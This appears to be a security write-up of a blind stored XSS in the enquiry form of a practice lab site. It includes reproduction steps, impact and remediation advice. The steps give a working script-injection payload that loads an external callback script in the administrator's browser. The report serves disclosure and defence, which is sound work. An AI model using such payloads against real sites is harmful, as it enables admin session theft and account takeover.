## Blind XSS - Freelance Full-Stack Developer

## Description
**Affected URL:** `https://freelance.pwnedbox.site/`

A blind stored Cross-Site Scripting (XSS) vulnerability exists in the "Enquiry" feature of the application. User input submitted through the Full Name and Message fields is stored server-side without sanitization and rendered back unencoded when an administrator views the submitted enquiry in the admin panel. Because the attacker cannot directly observe the execution (it only fires in a privileged user's browser), an out-of-band XSS callback service was used to confirm execution.

This is a security issue because the injected script is persisted in the enquiry data and executes in the administrator's browser context, with the administrator's session privileges, when the enquiry is viewed, without the attacker needing visibility into the admin panel.

## Steps to Reproduce
1. Open `https://freelance.pwnedbox.site/` and scroll to the "Enquiry" section at the bottom of the page.
2. Enter the payload `'"><script src=https://xss.report/c/navi></script>` into the Full Name and Message fields and submit the enquiry.
3. Log in to the lab's admin interface at `https://freelance.pwnedbox.site/admin/login.php`.
4. Open the submitted enquiry from the admin panel.
5. Observe that the stored payload executes in the administrator's browser, loading the external script from the XSS callback domain.
6. Check the XSS dashboard (xss.report) and confirm that a callback was captured, confirming successful blind stored XSS execution against the administrator.

## POC

Step 1: Submit the enquiry with payload `'"><script src=https://xss.report/c/navi></script>` in the Full Name and Message fields.

<img width="956" height="533" alt="image" src="https://github.com/user-attachments/assets/b19311dc-33cb-42f5-9fd1-df847bd67e7b" />

Step 2: Log in to the admin panel and open the submitted enquiry.

<img width="959" height="507" alt="image" src="https://github.com/user-attachments/assets/f0ccf8bc-a199-4f1e-931a-2304266bca11" />

<img width="580" height="50" alt="image" src="https://github.com/user-attachments/assets/5c20ad45-2a2f-42c3-8905-8b2b6c4b08aa" />


Step 3: Check the XSS callback dashboard for the captured request.

<img width="959" height="461" alt="image" src="https://github.com/user-attachments/assets/c0a47286-f91e-4673-8ac3-e98c273a96a3" />

**Result:** The unsanitized payload is stored server-side and executes when viewed by the administrator, loading the external script and confirming a captured callback, demonstrating blind stored XSS.

## Impact
1. Attacker-controlled script executes in the administrator's browser session.
2. Admin session cookies/tokens can be stolen if not `HttpOnly`.
3. The administrator's account can be taken over via session hijacking.
4. Attacker gains visibility into privileged admin panel content/actions via the callback.
5. The attacker can pivot to further attacks using the compromised admin session.

## Remediation
1. Apply output encoding to the Full Name and Message fields wherever they are rendered, especially in the admin panel.
2. Sanitize and validate input server-side before storing it, rejecting HTML/script content.
3. Enforce a strict CSP to block loading of external scripts and inline script execution.
4. Set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies, especially for admin sessions.
5. Treat all user-submitted content as untrusted, including in internal/admin-only views.


Screenshot 6: DOM evidence showing injected HTML and an event handler executing in the admin page.

<img width="753" height="248" alt="image" src="https://github.com/user-attachments/assets/25bd7c3b-31c4-4dc8-ad7b-9e61efa6cfd5" />

impact


remediation 





